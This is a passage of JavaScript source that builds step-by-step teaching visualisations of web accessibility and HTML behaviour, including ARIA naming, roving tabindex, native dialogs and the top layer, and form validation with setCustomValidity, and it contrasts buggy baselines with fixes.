                f("main", dom, [lead, trig, tip, t("  \"for details.\"", "is-done")], "All end tags match their start tags. There is one intact paragraph and no extra empty one."),
                f("main", "CSS after parsing", [t(".lead .tooltip-box matches 1 element", "is-done"), t("position: absolute; display: none", "is-act")], "The selector now matches. CSS may turn the span into a positioned box; it is hidden until needed."),
                f("main", "Show it", [t(".trigger:hover -> display: block", "is-done"), t(".trigger:focus-visible -> display: block", "is-done")], "The tooltip appears on mouse hover, and also on keyboard focus because the trigger has <code>tabindex=\"0\"</code>."),
                f("main", "Screen reader", [t("aria-describedby='sla-tip'", "is-done"), t("\"SLA, 99.99% uptime\"", "is-done")], "<code>aria-describedby</code> links the trigger to the tooltip text, so it is announced."),
                f("main", "Rule", [t("phrasing inside <p>", "is-done"), t("need blocks? use <div class='lead'>", "is-act")], "<b>Conclusion.</b> Inside <code>&lt;p&gt;</code> use only phrasing tags and style them with CSS. If you need real blocks, make the wrapper a <code>&lt;div&gt;</code>."),
            ]);
        },
    };

    VIZ["t18-a11y-tree"] = {
        title: "W3C Accessible Name Computation Priority Ladder",
        legend: [["lg-done", "winning name source"], ["lg-cmp", "overridden lower priority"], ["lg-act", "evaluating step"]],
        build() {
            const ladder = ["aria-labelledby", "aria-label", "<label for>", "inner text", "title"];
            const f = (win, gone, name, note) => {
                const marks = {}, tags = {};
                ladder.forEach((_, i) => {
                    if (i < gone) { marks[i] = "is-out"; tags[i] = "removed"; }
                    else if (i === win) { marks[i] = "is-done"; tags[i] = "wins"; }
                    else if (win >= 0) { marks[i] = "is-dim"; tags[i] = "ignored"; }
                });
                return {
                    stage: stackHTML(namedRow("Sources", ladder, marks, tags), flagRow("Computed name", [{ t: name, c: win >= 0 ? "is-done" : "is-act" }])),
                    note,
                };
            };
            return trace([
                f(-1, 0, "not computed yet", "A button has five possible name sources. The accessibility tree gives each element a role, a name, a state and a value. The browser checks sources from left to right and takes the first that exists."),
                f(0, 0, "\"Billing Close\"", "<code>aria-labelledby=\"hdr action\"</code> is first. It joins the text of the two referenced elements and beats everything else, even if those elements are hidden."),
                f(1, 1, "\"Close modal\"", "Remove it, and <code>aria-label=\"Close modal\"</code> wins. It is an invisible string that replaces the visible content."),
                f(2, 2, "\"Close billing panel\"", "Next is the native HTML link: <code>&lt;label for&gt;</code> here (<code>alt</code>, <code>&lt;legend&gt;</code> or <code>&lt;caption&gt;</code> for other elements)."),
                f(3, 3, "\"×\"", "Then the element's own text, including CSS <code>::before</code> and <code>::after</code> content. A bare <code>×</code> is a poor name."),
                f(4, 4, "\"Dismiss\"", "With no text at all, <code>title=\"Dismiss\"</code> is the last fallback. It is weak: touch users never see it."),
                { stage: stackHTML(namedRow("Sources", ladder, { 0: "is-out", 1: "is-out", 2: "is-out", 3: "is-out", 4: "is-out" }), flagRow("Computed name", [{ t: "\"\" (empty)", c: "is-out" }])), note: "With no source at all the name is empty and a screen reader only says <code>button</code>. Every control needs a name." },
                { stage: flagRow("Voice control", [{ t: "visible: Buy" }, { t: "aria-label: Purchase plan", c: "is-out" }, { t: "say \"Click Buy\" fails", c: "is-out" }]), note: "A voice user says what they see. If the name does not contain the visible word <code>Buy</code>, the command fails (WCAG <code>2.5.3</code>)." },
                { stage: flagRow("Voice control", [{ t: "visible: Buy" }, { t: "name: Buy Enterprise Plan", c: "is-done" }, { t: "say \"Click Buy\" works", c: "is-done" }]), note: "Start the name with the visible text and add context after it." },
                { stage: flagRow("Order of choice", [{ t: "1. native text and labels", c: "is-done" }, { t: "2. aria-labelledby", c: "is-done" }, { t: "3. aria-label", c: "is-cmp" }]), note: "<b>Conclusion.</b> Priority is <code>aria-labelledby</code>, <code>aria-label</code>, native label, content, <code>title</code>. Prefer visible native text, and keep those words in any ARIA name." },
            ]);
        },
    };

    VIZ["q18-a11y-audit-fixes"] = {
        title: "Fixing 3 Fatal A11y Bugs: Unnamed SVG, Focusable aria-hidden & Late Toast",
        legend: [["lg-out", "WCAG failure"], ["lg-done", "verified accessible"]],
        options: [
            { value: "fixed", label: "Optimal: aria-label + inert + Persistent role='status'" },
            { value: "broken", label: "Baseline: Unnamed Icon + aria-hidden Trap + Late Live Div" },
        ],
        build(opt = "fixed") {
            const f = (marks, label, items, note) => ({
                stage: stackHTML(
                    namedRow("Parts", ["close button", "closed drawer", "toast"], marks),
                    flagRow(label, items)
                ),
                note,
            });
            const on = (i, c = "is-active") => ({ [i]: c });
            if (opt === "broken") {
                return trace([
                    f({}, "audit", [{ t: "3 parts of a notification drawer" }], "A notification drawer has an icon-only close button, a collapsible panel with a link, and a <code>Saved</code> toast. We test each with keyboard and screen reader."),
                    f(on(0), "button", [{ t: "<button><svg>…</svg></button>", c: "is-act" }], "The button contains only an icon. There is no text and no label."),
                    f(on(0, "is-out"), "heard", [{ t: "name = \"\"", c: "is-out" }, { t: "\"button\"", c: "is-out" }], "A screen reader just says <code>button</code>. A blind user cannot know that it closes the drawer."),
                    f({ 0: "is-out", 1: "is-active" }, "drawer", [{ t: "opacity: 0", c: "is-act" }, { t: "aria-hidden='true'", c: "is-act" }], "The closed drawer is made transparent and hidden from screen readers."),
                    f({ 0: "is-out", 1: "is-out" }, "Tab", [{ t: "focus enters the invisible link", c: "is-out" }, { t: "nothing is announced", c: "is-out" }], "The link inside can still get focus. Keyboard focus disappears into something that cannot be seen or heard (ARIA rule 4)."),
                    f({ 0: "is-out", 1: "is-out", 2: "is-active" }, "toast", [{ t: "insert <div aria-live='polite'>Saved</div>", c: "is-act" }], "After saving, the script creates a new live region with the text already inside."),
                    f({ 0: "is-out", 1: "is-out", 2: "is-out" }, "heard", [{ t: "often nothing", c: "is-out" }], "Screen readers watch for changes inside regions that already exist. A region that appears together with its text is often missed."),
                    f({ 0: "is-out", 1: "is-out", 2: "is-out" }, "verdict", [{ t: "3 failures", c: "is-out" }], "<b>Conclusion.</b> Visual tricks are not enough: unnamed icons, <code>aria-hidden</code> on focusable content and late live regions each block real users."),
                ]);
            }
            return trace([
                f({ 0: "is-out", 1: "is-out", 2: "is-out" }, "start", [{ t: "3 failures to fix", c: "is-out" }], "The drawer has an unnamed button, a focusable hidden panel and a silent toast. We fix them one at a time."),
                f({ 0: "is-active", 1: "is-out", 2: "is-out" }, "fix 1", [{ t: "aria-label='Close notifications'", c: "is-act" }], "Give the <code>&lt;button&gt;</code> a name with <code>aria-label</code>."),
                f({ 0: "is-done", 1: "is-out", 2: "is-out" }, "icon", [{ t: "<svg aria-hidden='true' focusable='false'>", c: "is-done" }, { t: "\"Close notifications, button\"", c: "is-done" }], "Hide the decorative SVG from the tree. The screen reader now says the name and the role."),
                f({ 0: "is-done", 1: "is-active", 2: "is-out" }, "fix 2", [{ t: "<aside class='drawer-closed' inert>", c: "is-act" }], "Put <code>inert</code> on the closed drawer and remove the hand-written <code>aria-hidden</code>."),
                f({ 0: "is-done", 1: "is-done", 2: "is-out" }, "Tab", [{ t: "no focus", c: "is-done" }, { t: "no clicks", c: "is-done" }, { t: "not in a11y tree", c: "is-done" }], "<code>inert</code> removes the whole subtree from Tab order, clicks and the accessibility tree at once."),
                f({ 0: "is-done", 1: "is-done", 2: "is-active" }, "fix 3", [{ t: "<div role='status' aria-live='polite'></div>", c: "is-act" }, { t: "present from page load" }], "Keep one empty live region in the page from the start, so the screen reader registers it."),
                f({ 0: "is-done", 1: "is-done", 2: "is-active" }, "save", [{ t: "region.textContent = 'Settings saved'", c: "is-act" }], "When saving finishes, only the text inside the existing region changes."),
                f({ 0: "is-done", 1: "is-done", 2: "is-done" }, "heard", [{ t: "\"Settings saved\"", c: "is-done" }, { t: "after current speech", c: "is-cmp" }], "The change is announced politely: it waits for the current sentence and does not move focus."),
                f({ 0: "is-done", 1: "is-done", 2: "is-done" }, "rule", [{ t: "name it", c: "is-done" }, { t: "inert it", c: "is-done" }, { t: "pre-mount it", c: "is-done" }], "<b>Conclusion.</b> Name icon buttons, make closed panels <code>inert</code>, and write toast text into a live region that already exists."),
            ]);
        },
    };

    VIZ["t19-roving-tabindex"] = {
        title: "Roving tabindex Across a 4-Item Composite Toolbar / Tablist",
        legend: [["lg-done", "tabindex='0' (active Tab stop)"], ["lg-cmp", "tabindex='-1' (Arrow-focusable)"], ["lg-act", "keypress"]],
        build() {
            const tabs = ["Overview", "Metrics", "Logs", "Alerts"];
            const f = (zero, focus, key, what, note) => {
                const marks = {}, tags = {};
                tabs.forEach((_, i) => {
                    marks[i] = i === focus ? "is-active" : i === zero ? "is-done" : "is-cmp";
                    tags[i] = zero < 0 ? "0" : i === zero ? "tabindex=0" : "-1";
                });
                return {
                    stage: stackHTML(namedRow("Tabs", tabs, marks, tags), rowHTML(key, [{ t: what, c: "is-act" }])),
                    note,
                };
            };
            return trace([
                f(-1, -1, "Problem", "4 buttons = 4 Tab stops", "A tablist has four native buttons. Each is in the Tab order, so a keyboard user presses <code>Tab</code> four times to get past the group."),
                f(0, -1, "Setup", "one item 0, the rest -1", "Roving <code>tabindex</code>: the active tab gets <code>tabindex=\"0\"</code>, the other three get <code>-1</code>."),
                f(0, 0, "Tab", "enter the group", "<code>Tab</code> enters the group and lands on <code>Overview</code>, the only item in the Tab order."),
                f(1, 1, "ArrowRight", "index 0 -> 1", "The script gives <code>Metrics</code> <code>tabindex=\"0\"</code>, sets <code>Overview</code> to <code>-1</code> and calls <code>focus()</code> on <code>Metrics</code>."),
                f(2, 2, "ArrowRight", "index 1 -> 2", "Again: the <code>0</code> and the focus move together to <code>Logs</code>."),
                f(3, 3, "End", "jump to index 3", "<code>End</code> jumps to the last tab, <code>Alerts</code>. <code>Home</code> would jump to the first."),
                f(0, 0, "ArrowRight", "(3 + 1) % 4 = 0", "At the end, <code>ArrowRight</code> wraps to the start using the remainder <code>% 4</code>."),
                f(3, 3, "ArrowLeft", "(0 - 1 + 4) % 4 = 3", "<code>ArrowLeft</code> wraps the other way. Adding <code>4</code> keeps the number positive."),
                f(3, -1, "Tab", "leave the group", "One <code>Tab</code> leaves the whole group, because the other three tabs are <code>-1</code>."),
                f(3, 3, "Shift+Tab", "back to Alerts", "<code>Shift+Tab</code> returns to <code>Alerts</code>: it still holds <code>tabindex=\"0\"</code>, so the group remembers its place."),
                f(3, -1, "Rule", "1 Tab stop + arrow keys", "<b>Conclusion.</b> In a composite widget keep exactly one item at <code>tabindex=\"0\"</code> and move it with the arrow keys, <code>Home</code> and <code>End</code>."),
            ]);
        },
    };

    VIZ["q19-tablist-roving"] = {
        title: "WAI-ARIA Tablist Navigation: 3 Plain Buttons vs Roving tabindex",
        legend: [["lg-out", "extra Tab stops / no role"], ["lg-done", "1 Tab stop + APG roles"]],
        options: [
            { value: "roving", label: "Optimal: role='tablist' + Roving tabindex + Arrow Keys" },
            { value: "naive", label: "Baseline: 3 Plain <button> Elements" },
        ],
        build(opt = "roving") {
            const items = ["Overview", "Metrics", "Logs", "panel link"];
            const f = (marks, tags, key, what, c, note) => ({
                stage: stackHTML(namedRow("Buttons", items, marks, tags), flagRow(key, [{ t: what, c }])),
                note,
            });
            if (opt === "naive") {
                const at = (i) => ({ [i]: "is-active" });
                return trace([
                    f({}, {}, "setup", "3 plain <button> elements", "is-act", "Three plain buttons act as tabs, followed by the content of the open panel, which holds a link."),
                    f(at(0), { 0: "Tab 1" }, "Tab", "heard: \"Overview, button\"", "is-act", "<code>Tab</code> lands on <code>Overview</code>. It is announced as a plain button, not as a selected tab."),
                    f(at(1), { 1: "Tab 2" }, "Tab", "inactive button", "is-out", "The next <code>Tab</code> goes to <code>Metrics</code>, an inactive button."),
                    f(at(2), { 2: "Tab 3" }, "Tab", "inactive button", "is-out", "Another <code>Tab</code> for <code>Logs</code>."),
                    f(at(3), { 3: "Tab 4" }, "Tab", "panel content reached", "is-cmp", "Only the fourth press reaches the panel. With <code>12</code> buttons it would take <code>13</code>."),
                    f(at(0), { 0: "focus" }, "ArrowRight", "nothing happens", "is-out", "Back on <code>Overview</code>, pressing <code>ArrowRight</code> does nothing. Plain buttons have no arrow-key behaviour."),
                    f(at(1), { 1: "clicked" }, "Enter on Metrics", "selection is only visual", "is-out", "Activating <code>Metrics</code> can swap the panel, but without <code>aria-selected</code> a screen reader is not told which tab is open."),
                    f({ 0: "is-out", 1: "is-out", 2: "is-out" }, {}, "missing", "role=tablist / tab / tabpanel, aria-selected, aria-controls", "is-out", "Nothing says these buttons belong together or which panel each one controls."),
                    f({ 0: "is-out", 1: "is-out", 2: "is-out" }, {}, "verdict", "extra Tab stops + no tab meaning", "is-out", "<b>Conclusion.</b> Buttons that look like tabs are not tabs. Add the ARIA tab roles and roving <code>tabindex</code> with arrow keys."),
                ]);
            }
            const state = (sel, focus, key, what, note) => {
                const marks = {}, tags = {};
                [0, 1, 2].forEach((i) => {
                    marks[i] = i === focus ? "is-active" : i === sel ? "is-done" : "is-dim";
                    tags[i] = i === sel ? "0, selected" : "-1";
                });
                if (focus === 3) marks[3] = "is-active";
                return f(marks, tags, key, what, "is-act", note);
            };
            return trace([
                state(0, -1, "setup", "role=tablist > 3 role=tab", "Three tabs sit in a <code>role=\"tablist\"</code>. Only <code>Overview</code> has <code>tabindex=\"0\"</code> and <code>aria-selected=\"true\"</code>; its panel is visible."),
                state(0, 0, "Tab", "heard: \"Overview, tab, selected, 1 of 3\"", "<code>Tab</code> enters the list on the selected tab, and the role and position are announced."),
                state(1, 1, "ArrowRight", "next = (0 + 1) % 3 = 1", "Focus moves to <code>Metrics</code>. It gets <code>tabindex=\"0\"</code> and <code>aria-selected=\"true\"</code>; <code>Overview</code> gets <code>-1</code> and <code>false</code>."),
                state(1, 1, "panels", "#panel-metrics shown, others hidden", "In the same update the Metrics panel loses <code>hidden</code> and the Overview panel gains it."),
                state(1, 3, "Tab", "skip Logs, go into the panel", "<code>Tab</code> skips the inactive tab and goes straight into the open panel."),
                state(1, 1, "Shift+Tab", "back to Metrics", "<code>Shift+Tab</code> returns to <code>Metrics</code>, the only tab in the Tab order."),
                state(2, 2, "End", "jump to Logs", "<code>End</code> selects the last tab, <code>Logs</code>. <code>Home</code> selects the first."),
                state(0, 0, "ArrowRight", "(2 + 1) % 3 = 0", "<code>ArrowRight</code> on the last tab wraps back to <code>Overview</code>."),
                state(0, -1, "rule", "1 Tab stop + arrows", "<b>Conclusion.</b> Tab roles give the meaning, and roving <code>tabindex</code> with arrow keys gives one fast <code>Tab</code> stop for the whole group."),
            ]);
        },
    };

    VIZ["t20-top-layer-primitives"] = {
        title: "Browser Top Layer Plane vs Document overflow: hidden & z-index: 999999",
        legend: [["lg-out", "trapped in document tree"], ["lg-done", "Top Layer (above everything!)"], ["lg-act", "promoting"]],
        build() {
            const doc = (title, boxes, H = 196) => layoutStageSVG(760, H, title, boxes);
            const b = (x, y, w, label, state) => ({ x, y, w, h: 30, label, state });
            const base = (tag = "") => [b(40, 38, 680, `header (z-index: 999999)${tag}`, tag ? "n-idle" : "n-cmp"), b(40, 78, 250, `card${tag || ": overflow hidden"}`, "n-idle")];
            const dlg = (st = "n-done") => b(130, 112, 500, "top layer 1: <dialog> + ::backdrop", st);
            const pop = (st = "n-done") => b(230, 148, 300, "top layer 2: [popover]", st);
            return trace([
                { stage: doc("Normal document", base()), note: "A page has a header with <code>z-index: 999999</code> and a card with <code>overflow: hidden</code> and <code>transform</code>. A button in the card opens a dialog." },
                { stage: doc("A normal popup inside the card", [...base(), b(310, 78, 330, "absolute popup: clipped", "n-out")]), note: "A plain absolutely positioned popup inside the card is cut off by <code>overflow: hidden</code>. A bigger <code>z-index</code> cannot help with clipping." },
                { stage: doc("dialog.showModal()", [...base(), dlg("n-act")]), note: "<code>dialog.showModal()</code> moves the dialog to the <b>top layer</b>, a plane painted above the whole document. The card can no longer clip it." },
                { stage: doc("The header does not matter", [...base(), dlg()]), note: "The header's <code>999999</code> is irrelevant: <code>z-index</code> only orders things inside the document, and the top layer is above all of it." },
                { stage: doc("::backdrop and inert background", [...base(", inert"), dlg()]), note: "A <code>::backdrop</code> covers the page and the rest of the document becomes <code>inert</code>, so Tab and screen readers stay inside the dialog." },
                { stage: doc("Open a popover inside the dialog", [...base(", inert"), dlg(), pop("n-act")]), note: "A button in the dialog opens a <code>popover=\"auto\"</code> with <code>popovertarget</code>, no JavaScript. It enters the top layer after the dialog, so it paints above it." },
                { stage: doc("Escape: the last one opened closes first", [...base(", inert"), dlg("n-act"), b(230, 148, 300, "popover: closed", "n-idle")]), note: "<code>Escape</code> closes the popover first. An <code>auto</code> popover also closes on a click outside it. The dialog stays open." },
                { stage: doc("Escape again", [...base(), b(310, 78, 330, "focus back on opener", "n-done")]), note: "A second <code>Escape</code> fires <code>cancel</code> and then <code>close</code>. The page is interactive again and focus returns to the button that opened the dialog." },
                { stage: doc("Contrast: dialog.show()", [...base(), b(310, 78, 330, "non-modal dialog: no top layer", "n-cmp")]), note: "<code>dialog.show()</code> is different: no top layer, no backdrop, no <code>inert</code>. The dialog is a normal positioned box and can be clipped." },
                { stage: doc("Result", [...base(), dlg(), pop()]), note: "<b>Conclusion.</b> <code>showModal()</code> and <code>[popover]</code> use the top layer, so they escape clipping and <code>z-index</code> fights and need no portal library." },
            ]);
        },
    };

    VIZ["q20-dialog-top-layer"] = {
        title: "Native <dialog> Modal Lifecycle & Avoiding the display: flex CSS Trap",
        legend: [["lg-act", "current step"], ["lg-out", "closed dialog stuck visible!"], ["lg-done", "clean Top-Layer modal"]],
        options: [
            { value: "scoped", label: "Optimal: dialog[open] { display: grid } + method='dialog'" },
            { value: "trap", label: "Baseline Bug: Unscoped .confirm-dialog { display: flex }" },
        ],
        build(opt = "scoped") {
            const screen = (label, page, pageState, dlg, dlgState) =>
                layoutStageSVG(760, 150, label, [
                    { x: 40, y: 38, w: 680, h: 36, label: page, state: pageState },
                    { x: 170, y: 90, w: 420, h: 40, label: dlg, state: dlgState },
                ]);
            const step = (stage, chips, note) => ({ stage: stackHTML(stage, flagRow("state", chips)), note });
            if (opt === "trap") {
                const trigger = "page with [Delete Cluster] button";
                return trace([
                    step(screen("The browser's own rule", trigger, "n-idle", "<dialog>: display: none", "n-idle"), [{ t: "no [open] attribute" }], "A closed <code>&lt;dialog&gt;</code> is hidden by one rule in the browser stylesheet: <code>dialog:not([open]) { display: none }</code>."),
                    step(screen("Author CSS adds a layout", trigger, "n-idle", ".confirm-dialog { display: flex }", "n-act"), [{ t: "author rule", c: "is-act" }, { t: "no [open] in the selector", c: "is-out" }], "A developer wants a flex layout and writes <code>.confirm-dialog { display: flex }</code>. The selector does not mention <code>[open]</code>."),
                    step(screen("The cascade compares the two rules", trigger, "n-idle", "display: flex wins over display: none", "n-cmp"), [{ t: "author origin beats browser origin", c: "is-cmp" }, { t: "specificity is not even compared" }], "Both rules match the closed dialog. An author rule always beats a browser (user-agent) rule, so <code>display</code> becomes <code>flex</code>."),
                    step(screen("Page load", trigger, "n-idle", "closed dialog is VISIBLE", "n-out"), [{ t: "open = false", c: "is-cmp" }, { t: "display = flex", c: "is-out" }], "The page loads and the confirmation box is on the screen, although nobody opened it. It has no backdrop and the page behind it stays clickable."),
                    step(screen("showModal()", "page: inert behind ::backdrop", "n-idle", "modal dialog in the top layer", "n-act"), [{ t: "open = true" }, { t: "looks correct", c: "is-done" }], "The user clicks <code>Delete Cluster</code> and the code calls <code>showModal()</code>. While the dialog is open it looks right, so the bug is easy to miss in a test."),
                    step(screen("The user presses Cancel", trigger, "n-idle", "closed dialog STILL visible", "n-out"), [{ t: "open = false", c: "is-cmp" }, { t: "display = flex", c: "is-out" }], "<code>close()</code> removes <code>[open]</code> and takes the dialog out of the top layer. The author rule still matches, so the box stays on the screen."),
                    step(screen("The broken box is not a modal", trigger, "n-idle", "buttons still reachable with Tab", "n-out"), [{ t: "no focus trap", c: "is-out" }, { t: "no backdrop", c: "is-out" }], "The leftover box is a plain part of the page. A keyboard user can Tab into its <code>Delete Cluster</code> button even though no confirmation is running."),
                    step(screen("Fix: scope the display rule", trigger, "n-idle", ".confirm-dialog[open] { display: flex }", "n-act"), [{ t: "rule needs [open]", c: "is-done" }], "Add the open state to the selector. When <code>[open]</code> is missing, the author rule no longer matches and the browser rule <code>display: none</code> applies again."),
                    step(screen("After the fix", trigger, "n-done", "closed: display: none", "n-idle"), [{ t: "closed = hidden", c: "is-done" }, { t: "open = flex", c: "is-done" }], "<b>Conclusion.</b> Set <code>display: flex</code> or <code>grid</code> only on <code>dialog[open]</code> and <code>[popover]:popover-open</code>, never on the bare element or class."),
                ]);
            }
            const trigger = "page with [Delete Cluster] button";
            const inert = "page: inert behind ::backdrop";
            return trace([
                step(screen("Closed", trigger, "n-idle", "<dialog>: display: none", "n-idle"), [{ t: "open = false" }, { t: 'returnValue = ""' }], "The dialog is in the markup but closed. The layout rule is <code>.confirm-dialog[open] { display: grid }</code>, so it does not match yet and nothing is drawn."),
                step(screen("Click the trigger", "[Delete Cluster] has focus", "n-act", "still closed", "n-idle"), [{ t: "click #delete-trigger", c: "is-act" }, { t: "next: showModal()" }], "The user activates <code>Delete Cluster</code>. The click handler calls <code>dialog.showModal()</code>, and the browser remembers where the focus was."),
                step(screen("Top layer", trigger, "n-idle", "dialog[open] { display: grid }", "n-act"), [{ t: "open = true", c: "is-act" }, { t: "painted above every z-index", c: "is-done" }], "<code>showModal()</code> adds <code>[open]</code> and moves the dialog to the top layer. A parent with <code>overflow: hidden</code> can no longer clip it."),
                step(screen("Backdrop and inert page", inert, "n-cmp", "modal dialog", "n-done"), [{ t: "::backdrop dims and blurs" }, { t: "page is inert", c: "is-done" }], "A <code>::backdrop</code> covers the page. The rest of the document is <code>inert</code>: it cannot be clicked or reached with <code>Tab</code>, with no script."),
                step(screen("Focus starts on the safe button", inert, "n-idle", "[Cancel] autofocus   [Delete Cluster]", "n-act"), [{ t: "focus: Cancel", c: "is-done" }, { t: "Enter = cancel", c: "is-done" }], "<code>autofocus</code> puts the focus on <code>Cancel</code>. A quick press of <code>Enter</code> cannot delete the cluster by accident."),
                step(screen("The user chooses", inert, "n-idle", "submit button value=\"delete\"", "n-act"), [{ t: "form method=dialog", c: "is-act" }, { t: "no request is sent" }], "The user moves to <code>Delete Cluster</code> and presses it. It is a submit button inside <code>&lt;form method=\"dialog\"&gt;</code>, so the form closes the dialog instead of sending data."),
                step(screen("Closed with an answer", trigger, "n-idle", "open removed, display: none", "n-done"), [{ t: 'returnValue = "delete"', c: "is-done" }, { t: "close event fires", c: "is-act" }], "The browser copies the button <code>value</code> into <code>dialog.returnValue</code>, removes <code>[open]</code> and fires <code>close</code>. The handler checks for <code>\"delete\"</code>."),
                step(screen("Focus returns", "[Delete Cluster] has focus again", "n-done", "hidden", "n-idle"), [{ t: "page interactive again", c: "is-done" }, { t: "focus restored", c: "is-done" }], "The page is no longer inert and the browser puts the focus back on the button that had it before. A keyboard user continues from the same place."),
                step(screen("What the platform did for you", trigger, "n-done", "no portal, no focus-trap library", "n-done"), [{ t: "top layer", c: "is-done" }, { t: "inert", c: "is-done" }, { t: "Escape", c: "is-done" }, { t: "returnValue", c: "is-done" }], "<b>Conclusion.</b> <code>showModal()</code>, <code>&lt;form method=\"dialog\"&gt;</code> and <code>.confirm-dialog[open]</code> give a safe modal: top layer, inert page, Escape, answer value and focus return."),
            ]);
        },
    };

    VIZ["t21-validity-lifecycle"] = {
        title: "Native Form Constraint Validation & ValidityState Lifecycle",
        legend: [["lg-act", "current step"], ["lg-out", "invalid flag true"], ["lg-done", "all flags clear -> valid"]],
        build() {
            const step = (value, flags, ui, note) => ({
                stage: stackHTML(
                    flagRow("value", [{ t: value, c: "is-act" }]),
                    flagRow("validity", flags.map(([t, c]) => ({ t, c }))),
                    flagRow("on screen", ui.map(([t, c]) => ({ t, c })))
                ),
                note,
            });
            const bad = "is-out";
            const ok = "is-done";
            return trace([
                step('""', [["valueMissing", bad], ["valid = false", bad]], [["no red yet", ok]], "The field is <code>&lt;input required minlength=\"8\" pattern=\"[a-z0-9\\-]+\"&gt;</code>. On load it is empty, so <code>validity.valueMissing</code> is already true and <code>:invalid</code> matches."),
                step('""', [["valueMissing", bad], ["valid = false", bad]], [[":invalid matches", "is-cmp"], [":user-invalid does not", ok]], "The page stays calm. <code>:user-invalid</code> waits until the user has worked with the field, so an untouched form shows no errors."),
                step('"Abc"', [["valueMissing: false", ok], ["patternMismatch", bad], ["tooShort", bad]], [["still typing", "is-act"]], "The user types <code>Abc</code>. The value is no longer missing, but the capital <code>A</code> breaks the pattern and <code>3 &lt; 8</code> sets <code>tooShort</code>."),
                step('"Abc" (field left)', [["patternMismatch", bad], ["tooShort", bad], ["valid = false", bad]], [[":user-invalid matches", bad], ["red border", bad]], "The user leaves the field. Now <code>:user-invalid</code> matches and the CSS draws the error style."),
                step('"Abc" (submit)', [["checkValidity() = false", bad]], [["preventDefault()", "is-act"], ["focus first invalid field", "is-act"], ['aria-invalid="true" + message', bad]], "With <code>novalidate</code> the form shows no browser bubble. The submit handler sees <code>checkValidity() === false</code>, writes the message and moves focus to the field."),
                step('"abc"', [["patternMismatch: false", ok], ["tooShort", bad]], [["message: at least 8 characters", bad]], "The user changes the value to <code>abc</code>. The pattern is satisfied now; only <code>tooShort</code> is left, so the message names that one rule."),
                step('"prod-eu-01"', [["patternMismatch: false", ok], ["tooShort: false", ok], ["valid = true", ok]], [["red style removed", ok]], "At <code>prod-eu-01</code> (10 characters) every flag is false. <code>:user-invalid</code> stops matching and the handler removes <code>aria-invalid</code>."),
                step('"prod-eu-01" (server: taken)', [["customError", bad], ["valid = false", bad]], [['setCustomValidity("Name is taken")', "is-act"]], "Some rules only the server knows. The script reports them with <code>setCustomValidity(\"Name is taken\")</code>, which turns <code>customError</code> on. An empty string turns it off."),
                step('"prod-eu-02"', [['setCustomValidity("")', ok], ["valid = true", ok]], [["submit", ok], ["server checks again", "is-cmp"]], "<b>Conclusion.</b> <code>validity</code> flags drive the messages and <code>:user-invalid</code> sets the timing. Browser checks only help the user; the server must always validate again."),
            ]);
        },
    };

    VIZ["q21-custom-validity"] = {
        title: "Password Confirmation: Uncleared setCustomValidity Lockout vs Clean Reset",
        legend: [["lg-act", "current step"], ["lg-out", "stuck customError=true"], ["lg-done", "clears via setCustomValidity('')"]],
        options: [
            { value: "clean", label: "Optimal: setCustomValidity(pw === confirm ? '' : msg)" },
            { value: "stuck", label: "Baseline Bug: Missing setCustomValidity('') Reset" },
        ],
        build(opt = "clean") {
            const step = (pw, confirm, msg, extra, note) => ({
                stage: stackHTML(
                    flagRow("password", [{ t: pw }]),
                    flagRow("confirm", [{ t: confirm, c: "is-act" }]),
                    flagRow("custom message", [{ t: msg, c: msg === '""' ? "is-done" : "is-out" }]),
                    flagRow("result", [extra])
                ),
                note,
            });
            const full = '"correct-horse-99"';
            const err = '"Passwords must match."';
            if (opt === "stuck") {
                return trace([
                    step('""', '""', '""', { t: "customError: false", c: "is-done" }, "The buggy handler calls <code>setCustomValidity(...)</code> only when the two fields differ. It has no <code>else</code> branch."),
                    step(full, '""', '""', { t: "no error set yet" }, "The user types the password <code>correct-horse-99</code>. The confirmation field is still empty."),
                    step(full, '"c"', err, { t: "customError: true", c: "is-out" }, "The user types the first character of the confirmation. <code>c</code> is not equal to the password, so the handler stores an error message."),
                    step(full, '"correct-hors"', err, { t: "correct: still typing", c: "is-cmp" }, "While the user is still typing, an error is fair: the two values do differ."),
                    step(full, full, err, { t: "values match, error stays", c: "is-out" }, "Now both values are <code>correct-horse-99</code>. The <code>if</code> is false, so no code runs and the old message is still there."),
                    step(full, full, err, { t: "validity.valid: false", c: "is-out" }, "Any non-empty custom message keeps <code>validity.customError</code> true. The field is invalid although its value is right."),
                    step(full, full, err, { t: "submit blocked", c: "is-out" }, "The user presses <code>Create Account</code>. The browser says \"Passwords must match.\" and sends nothing."),
                    step('"correct-horse-99!"', '"correct-horse-99!"', err, { t: "still blocked", c: "is-out" }, "Retyping both fields does not help, because no line of code ever sets the message back to an empty string. The user can only reload the page."),
                    step(full, full, '""', { t: "fix: else branch with \"\"", c: "is-done" }, "<b>Conclusion.</b> A custom validator must set the state on every run: <code>setCustomValidity(match ? \"\" : message)</code>. Only the empty string clears <code>customError</code>."),
                ]);
            }
            return trace([
                step('""', '""', '""', { t: "listen to input on both fields", c: "is-act" }, "One function computes the message and passes it to <code>setCustomValidity()</code> on every <code>input</code> event of both password fields."),
                step(full, '""', '""', { t: "empty confirm: left to required" }, "The password is typed and confirm is empty. The message stays <code>\"\"</code>; the <code>required</code> attribute already covers an empty field."),
                step(full, '"c"', err, { t: "customError: true", c: "is-out" }, "At the first character the values differ, so <code>customError</code> turns true."),
                step(full, '"wrong"', err, { t: "submit would be blocked", c: "is-out" }, "A wrong confirmation such as <code>wrong</code> keeps the message. <code>aria-describedby</code> links the field to the error text <code>#pw-err</code>."),
                step(full, full, '""', { t: "customError: false", c: "is-done" }, "The user corrects it. The same line now passes <code>\"\"</code>, so the error is cleared on that very keystroke."),
                step('"correct-horse-99!"', full, err, { t: "error returns", c: "is-out" }, "Then the user edits the first field. Because the function also listens there, the mismatch is found at once."),
                step(full, full, '""', { t: "valid again", c: "is-done" }, "The password is put back. The message is <code>\"\"</code> again and both fields are valid."),
                step(full, full, '""', { t: 'autocomplete="new-password"', c: "is-done" }, "<code>autocomplete=\"new-password\"</code> on both fields lets a password manager suggest and save a strong password."),
                step(full, full, '""', { t: "form.checkValidity(): true", c: "is-done" }, "<b>Conclusion.</b> Calculate the message and always pass it to <code>setCustomValidity()</code>, also when it is empty. Then the form can never stay locked."),
            ]);
        },
    };

    VIZ["t22-svg-viewbox-dash"] = {
        title: "Inline SVG Coordinate Projection: viewBox='-50 -50 100 100' & pathLength='100'",
        legend: [["lg-act", "current step"], ["lg-done", "normalized 0..100 stroke"]],
        build() {
            const frame = (label, a, aState, b, bState) =>
